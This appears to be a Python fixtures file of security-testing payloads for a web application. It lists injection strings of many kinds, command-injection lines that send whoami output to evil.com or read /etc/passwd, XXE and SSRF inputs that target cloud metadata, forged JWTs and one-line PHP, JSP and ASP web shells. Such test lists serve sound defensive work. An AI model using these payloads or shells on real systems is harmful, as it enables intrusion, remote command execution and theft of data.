"""
Security Testing Payloads
Common attack vectors and payloads for security testing.
"""

# SQL Injection Payloads
SQL_INJECTION_PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "'; DROP TABLE users; --",
    "' UNION SELECT * FROM users --",
    "' UNION SELECT null, username, password FROM users --",
    "admin'--",
    "admin' /*",
    "' OR 1=1#",
    "' OR 'x'='x",
    "') OR ('1'='1",
    "') OR ('1'='1' --",
    "1' AND (SELECT COUNT(*) FROM users) > 0 --",
    "'; WAITFOR DELAY '00:00:05' --",
    "'; SELECT pg_sleep(5) --",
    "' OR (SELECT COUNT(*) FROM information_schema.tables) > 0 --",
    "' AND (SELECT SUBSTRING(@@version,1,1)) = '5",
    "' UNION SELECT @@version, null, null --",
]

# XSS Payloads
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "javascript:alert('XSS')",
    "<iframe src='javascript:alert(\"XSS\")'></iframe>",
    "<body onload=alert('XSS')>",
    "<input onfocus=alert('XSS') autofocus>",
    "<select onfocus=alert('XSS') autofocus>",
    "<textarea onfocus=alert('XSS') autofocus>",
    "<keygen onfocus=alert('XSS') autofocus>",
    "<video><source onerror='alert(\"XSS\")'>",
    "<audio src=x onerror=alert('XSS')>",
    "<details open ontoggle=alert('XSS')>",
    "'-alert('XSS')-'",
    "';alert('XSS');//",
    "\"><script>alert('XSS')</script>",
    "'/><script>alert('XSS')</script>",
    "<script src='data:text/javascript,alert(\"XSS\")'></script>",
]

# Command Injection Payloads
COMMAND_INJECTION_PAYLOADS = [
    "; ls -la",
    "| ls -la",
    "&& ls -la",
    "; cat /etc/passwd",
    "| cat /etc/passwd",
    "&& cat /etc/passwd",
    "; whoami",
    "| whoami",
    "&& whoami",
    "; id",
    "| id",
    "&& id",
    "; curl http://evil.com/$(whoami)",
    "| curl http://evil.com/$(whoami)",
    "&& curl http://evil.com/$(whoami)",
    "; python -c 'import os; os.system(\"ls\")'",
    "| python -c 'import os; os.system(\"ls\")'",
    "&& python -c 'import os; os.system(\"ls\")'",
    "; rm -rf /tmp/test",
    "| rm -rf /tmp/test",
    "&& rm -rf /tmp/test",
]

# Path Traversal Payloads
PATH_TRAVERSAL_PAYLOADS = [
    "../../../etc/passwd",
    "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "....//....//....//etc/passwd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "..%252F..%252F..%252Fetc%252Fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "..%c1%9c..%c1%9c..%c1%9cetc%c1%9cpasswd",
    "/var/www/../../etc/passwd",
    "/var/www/%2e%2e/%2e%2e/etc/passwd",
    "file:///etc/passwd",
    "file://localhost/etc/passwd",
    "..\\..\\..\\..\\windows\\system32\\config\\sam",
    "..\\..\\..\\..\\boot.ini",
    "/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "\\..\\..\\..\\etc\\passwd",
]

# NoSQL Injection Payloads
NOSQL_INJECTION_PAYLOADS = [
    "[$ne]=null",
    "[$gt]=",
    "[$lt]=",
    "[$exists]=true",
    "[$exists]=false",
    "[$regex]=.*",
    "[$where]=sleep(1000)",
    "[$where]=this.password.match(/.*/) && sleep(1000)",
    "'; return this.username == 'admin' && this.password.match(/.*/) && sleep(1000) || '",
    "'; return '' == '' && sleep(1000) || '",
    "[$ne]=1",
    "[$in][]=admin",
    "[$nin][]=admin",
    "[$or][0][username]=admin",
    "[$or][0][password][$ne]=",
]

# JWT Attack Payloads
JWT_ATTACK_PAYLOADS = [
    # Algorithm confusion
    "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4ifQ.",
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.invalid_signature",
    # Weak secrets
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.4Adl-_pWOItKFLGL7tS8CPx7HbCKfWO3Z5pdOsHF9k",  # secret: secret
    # Expired tokens
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJleHAiOjE2MDk0NTkxOTl9.ZZgHpqhIDLlXLF8i_2iqRW0eAz9cQZFQ6ZXw-5q_Q8o",
]

# LDAP Injection Payloads
LDAP_INJECTION_PAYLOADS = [
    "*",
    "*)(&(objectClass=user)",
    "admin*)(&",
    "admin*)((|cn=*))",
    "admin*)(&(objectCategory=person)(objectClass=user))(cn=*",
    "*)(|(cn=*))(cn=*",
    "*)(|(cn=admin))(cn=*",
    "admin)(&(objectClass=*)",
    "admin)(|(cn=*))",
    "*)(objectClass=*",
    "*)(uid=*",
    "*))%00",
    "admin*",
    "adm*",
    "a*",
]

# Header Injection Payloads
HEADER_INJECTION_PAYLOADS = [
    "test\r\nSet-Cookie: admin=true",
    "test\nSet-Cookie: admin=true",
    "test\r\nLocation: http://evil.com",
    "test\nLocation: http://evil.com",
    "test\r\nContent-Length: 0\r\n\r\nHTTP/1.1 200 OK",
    "test\r\n\r\n<script>alert('XSS')</script>",
    "test%0d%0aSet-Cookie:%20admin=true",
    "test%0aSet-Cookie:%20admin=true",
    "test%0d%0aLocation:%20http://evil.com",
    "test%0d%0a%0d%0a<script>alert('XSS')</script>",
]

# XXE Payloads
XXE_PAYLOADS = [
    '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
    '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY test SYSTEM "http://evil.com/xxe">]><root>&test;</root>',
    '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY test SYSTEM "/proc/version">]><root>&test;</root>',
    '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///c:/windows/system32/drivers/etc/hosts">]><test>&xxe;</test>',
    '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
<!ENTITY % dtd SYSTEM "http://evil.com/evil.dtd">
%dtd;
]>
<test></test>''',
    '<!DOCTYPE test [<!ENTITY % init SYSTEM "data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk"> %init; ]><test></test>',
]

# Server-Side Request Forgery (SSRF) Payloads
SSRF_PAYLOADS = [
    "http://localhost:22",
    "http://127.0.0.1:22",
    "http://0.0.0.0:22",
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/metadata/instance?api-version=2017-08-01",
    "file:///etc/passwd",
    "file://localhost/etc/passwd",
    "gopher://127.0.0.1:22/",
    "dict://127.0.0.1:11211/",
    "ftp://127.0.0.1/",
    "ldap://127.0.0.1:389/",
    "sftp://127.0.0.1:22/",
]

# Template Injection Payloads
TEMPLATE_INJECTION_PAYLOADS = [
    "{{7*7}}",
    "${7*7}",
    "#{7*7}",
    "{{config}}",
    "{{self}}",
    "{{request}}",
    "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
    "${T(java.lang.Runtime).getRuntime().exec('cat /etc/passwd')}",
    "<%=7*7%>",
    "<%= system('ls') %>",
    "{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('cat /etc/passwd')\")()}}",
    "{{''.constructor.prototype.charAt=[].join;${{7*7}}}}",
    "{{constructor.constructor('return process')().mainModule.require('child_process').execSync('ls')}}",
]

# Buffer Overflow Payloads
BUFFER_OVERFLOW_PAYLOADS = [
    "A" * 100,
    "A" * 1000,
    "A" * 10000,
    "%s" * 100,
    "%n" * 100,
    "\x41" * 100,
    "\x90" * 100,  # NOP sled
]

# Email Injection Payloads
EMAIL_INJECTION_PAYLOADS = [
    "test@example.com\nBcc: admin@victim.com",
    "test@example.com\r\nBcc: admin@victim.com",
    "test@example.com%0ABcc: admin@victim.com",
    "test@example.com%0DBcc: admin@victim.com",
    "test@example.com%0D%0ABcc: admin@victim.com",
    "test@example.com\nSubject: Injected Subject",
    "test@example.com\r\nSubject: Injected Subject",
    "test@example.com%0ASubject:%20Injected%20Subject",
]

# Authentication Bypass Payloads
AUTH_BYPASS_PAYLOADS = [
    "admin",
    "administrator",
    "admin'--",
    "admin'/*",
    "' OR '1'='1' --",
    "' OR 1=1 --",
    "admin' OR '1'='1",
    "' OR 'a'='a",
    "' OR 1=1#",
    "' OR 1=1/*",
    "') OR '1'='1 --",
    "') OR ('1'='1 --",
]

# File Upload Payloads
MALICIOUS_FILE_PAYLOADS = {
    "php_shell": {
        "filename": "shell.php",
        "content": b"<?php system($_GET['cmd']); ?>",
        "mime_type": "application/x-php"
    },
    "jsp_shell": {
        "filename": "shell.jsp",
        "content": b"<%@ page import='java.io.*' %><% Process p = Runtime.getRuntime().exec(request.getParameter('cmd')); %>",
        "mime_type": "application/java-archive"
    },
    "asp_shell": {
        "filename": "shell.asp",
        "content": b"<%eval request('cmd')%>",
        "mime_type": "application/x-asp"
    },
    "html_xss": {
        "filename": "xss.html",
        "content": b"<script>alert('XSS')</script>",
        "mime_type": "text/html"
    },
    "svg_xss": {
        "filename": "xss.svg",
        "content": b"<svg onload=alert('XSS')></svg>",
        "mime_type": "image/svg+xml"
    },
    "zip_bomb": {
        "filename": "bomb.zip",
        "content": b"PK\x03\x04" + b"\x00" * 1000,  # Simplified zip bomb signature
        "mime_type": "application/zip"
    }
}

# Rate Limiting Test Data
RATE_LIMIT_ENDPOINTS = [
    "/api/v1/auth/token",
    "/api/v1/auth/register",
    "/api/v1/auth/forgot-password",
    "/api/v1/auth/reset-password",
    "/api/v1/campaigns",
    "/api/v1/ai/generate",
    "/api/v1/email/send",
]

# Sensitive Data Patterns
SENSITIVE_DATA_PATTERNS = [
    r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b",  # Email
    r"\b(?:\d{4}[-\s]?){3}\d{4}\b",  # Credit card
    r"\b\d{3}-\d{2}-\d{4}\b",  # SSN
    r"\b[A-Z0-9]{20,40}\b",  # API key pattern
    r"password\s*[:=]\s*['\"][^'\"]*['\"]",  # Password in config
    r"secret\s*[:=]\s*['\"][^'\"]*['\"]",  # Secret in config
    r"token\s*[:=]\s*['\"][^'\"]*['\"]",  # Token in config
    r"key\s*[:=]\s*['\"][^'\"]*['\"]",  # Key in config
]

# Common Weak Passwords
WEAK_PASSWORDS = [
    "password",
    "123456",
    "password123",
    "admin",
    "qwerty",
    "letmein",
    "welcome",
    "monkey",
    "1234567890",
    "password1",
    "123456789",
    "guest",
    "test",
    "root",
    "administrator",
    "user",
    "demo",
    "changeme",
]

# Directory Traversal Wordlist
DIRECTORY_WORDLIST = [
    "admin",
    "administrator",
    "api",
    "backup",
    "backups",
    "config",
    "configs",
    "data",
    "database",
    "db",
    "debug",
    "dev",
    "docs",
    "downloads",
    "files",
    "hidden",
    "includes",
    "logs",
    "private",
    "secret",
    "secrets",
    "system",
    "temp",
    "tmp",
    "uploads",
    "www",
    ".env",
    ".git",
    ".svn",
    ".htaccess",
    ".htpasswd",
    "web.config",
    "config.php",
    "database.php",
    "settings.py",
]

# HTTP Method Override Payloads
HTTP_METHOD_OVERRIDES = [
    "PUT",
    "DELETE",
    "PATCH",
    "HEAD",
    "OPTIONS",
    "TRACE",
    "CONNECT",
]

# CORS Bypass Origins
CORS_BYPASS_ORIGINS = [
    "null",
    "file://",
    "data:",
    "localhost",
    "127.0.0.1",
    "evil.com",
    "evil.com.victim.com",
    "victim.com.evil.com",
    "victim_com",
    "victim.com_",
    "https://victim.com.evil.com",
    "https://victim.com%00.evil.com",
    "https://victim.com%2eevil.com",
]